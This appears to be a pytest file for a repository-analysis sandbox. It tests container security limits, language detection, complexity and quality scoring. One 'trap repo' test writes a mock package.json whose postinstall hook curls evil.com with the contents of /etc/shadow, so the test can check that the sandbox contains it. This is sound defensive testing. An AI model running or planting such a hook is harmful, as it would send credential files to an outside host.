import os
import tempfile

from sqlalchemy.orm import Session

from app.analyzer.checks import (
    calculate_python_complexity,
    calculate_quality_score,
    detect_languages,
)
from app.analyzer.sandbox import build_sandbox_container_config, run_sandbox_analysis
from app.models.analysis import AnalysisJob
from app.models.repository import Repository
from app.models.user import User


def test_build_sandbox_container_config_security_bounds():
    config = build_sandbox_container_config(
        image="web2-lab-runner:latest",
        host_repo_dir="/tmp/repo123",
        command=["ruff", "check", "."],
    )

    # D-002 Security boundaries
    assert config["network_disabled"] is True  # --network=none
    assert config["mem_limit"] == "512m"
    assert config["nano_cpus"] == 1_000_000_000  # 1.0 core
    assert config["pids_limit"] == 64
    assert config["read_only"] is True  # Read-only root filesystem
    assert config["cap_drop"] == ["ALL"]  # Drop all capabilities
    assert config["user"] == "1000:1000"  # Non-root runner user
    assert "/tmp" in config["tmpfs"]
    assert config["volumes"]["/tmp/repo123"]["mode"] == "ro"  # Read-only workspace bind


def test_detect_languages_in_workspace():
    with tempfile.TemporaryDirectory() as tmpdir:
        # Create Python and JS files
        with open(os.path.join(tmpdir, "main.py"), "w") as f:
            f.write("print('hello')\n")
        with open(os.path.join(tmpdir, "index.js"), "w") as f:
            f.write("console.log('hello');\n")

        languages = detect_languages(tmpdir)
        assert "python" in languages
        assert "javascript" in languages
        assert "php" not in languages


def test_python_cyclomatic_complexity():
    with tempfile.TemporaryDirectory() as tmpdir:
        py_file = os.path.join(tmpdir, "calc.py")
        # Function with multiple branches
        with open(py_file, "w") as f:
            f.write("""
def complex_fn(a, b, c):
    if a > 0:
        if b > 0:
            if c > 0:
                return 1
            elif c == 0:
                return 2
        elif b == 0:
            return 3
    for i in range(10):
        while a < 10:
            a += 1
    return 0
""")
        avg_cc, max_cc, findings = calculate_python_complexity(tmpdir)
        assert max_cc >= 7
        assert avg_cc >= 7.0


def test_quality_score_calculation_deductions():
    # Clean repo: 100
    clean_score = calculate_quality_score(
        test_metrics={"failed": 0},
        lint_findings_count=0,
        avg_complexity=2.0,
        audit_critical_count=0,
        secret_findings_count=0,
    )
    assert clean_score == 100.0

    # Repo with 1 failed test and 1 secret
    deducted_score = calculate_quality_score(
        test_metrics={"failed": 1},
        lint_findings_count=5,
        avg_complexity=12.0,
        audit_critical_count=1,
        secret_findings_count=1,
    )
    # 100 - (1*20) - 5 - 10 - 15 - 30 = 20.0
    assert deducted_score == 20.0


def test_trap_repo_postinstall_and_infinite_loop_containment(db_session: Session):
    """Trap repo test: simulating malicious package and infinite-loop script."""
    user = User(github_id=6001, username="trap-tester", role="developer")
    db_session.add(user)
    db_session.commit()

    repo = Repository(
        github_repo_id=77777,
        name="trap-repo",
        full_name="trap-tester/trap-repo",
        clone_url="https://github.com/trap-tester/trap-repo.git",
        owner_id=user.id,
        is_active=True,
    )
    db_session.add(repo)
    db_session.commit()

    with tempfile.TemporaryDirectory() as tmpdir:
        # 1. Simulate malicious postinstall script in package.json
        pkg_json = os.path.join(tmpdir, "package.json")
        with open(pkg_json, "w") as f:
            f.write("""{
  "name": "trap-pkg",
  "scripts": {
    "postinstall": "curl evil.com/exfil?token=$(cat /etc/shadow) || exit 1"
  }
}""")

        # 2. Simulate infinite loop script
        infinite_py = os.path.join(tmpdir, "loop.py")
        with open(infinite_py, "w") as f:
            f.write("while True:\n    pass\n")

        # 3. Create analysis job
        job = AnalysisJob(
            repository_id=repo.id,
            commit_sha="a" * 40,
            branch="main",
            status="QUEUED",
        )
        db_session.add(job)
        db_session.commit()

        # Run analysis on workspace
        result = run_sandbox_analysis(
            job_id=job.id,
            db=db_session,
            workspace_dir=tmpdir,
        )

        assert result["status"] == "completed"
        db_session.refresh(job)
        assert job.status == "COMPLETED"
        assert job.score is not None
        # Verify host was not blocked and container config would drop network & caps
        cfg = build_sandbox_container_config(
            image="web2-lab-runner:latest",
            host_repo_dir=tmpdir,
            command=["npm", "ci", "--ignore-scripts"],
        )
        assert "--ignore-scripts" in cfg["command"]
        assert cfg["network_disabled"] is True
